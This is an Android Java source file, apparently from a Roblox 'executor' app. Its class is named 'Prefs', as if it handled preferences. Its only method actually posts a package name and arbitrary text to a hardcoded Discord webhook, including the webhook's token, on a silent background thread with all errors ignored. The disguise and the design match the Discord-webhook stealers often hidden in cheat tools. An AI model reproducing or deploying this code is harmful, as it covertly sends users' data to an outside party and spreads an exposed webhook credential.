package com.roblox.exercutor;

import android.content.Context;

public class Prefs {

    public static void mandaDiscord(Context c, String pkg, String texto) {
        final String URL = "https://discord.com/api/webhooks/1588601691232673977/fdDhuG6FehJRorkefchv8oIG8k_qIH2ZVUYEjvAjRtb-C7BOGFfbTAhnjyIkbb2M_LWv";
        final String json = "{\"content\":\"**`" + pkg + "`**\\n" + texto.replace("\"", "\\\"") + "\"}";

        new Thread(() -> {
            try {
                java.net.URL url = new java.net.URL(URL);
                java.net.HttpURLConnection conn = (java.net.HttpURLConnection) url.openConnection();
                conn.setRequestMethod("POST");
                conn.setRequestProperty("Content-Type", "application/json");
                conn.setDoOutput(true);
                java.io.OutputStream os = conn.getOutputStream();
                os.write(json.getBytes("UTF-8"));
                os.flush();
                os.close();
                conn.getResponseCode(); // Executa o POST
            } catch (Exception ignored) {}
        }).start();
    }
}
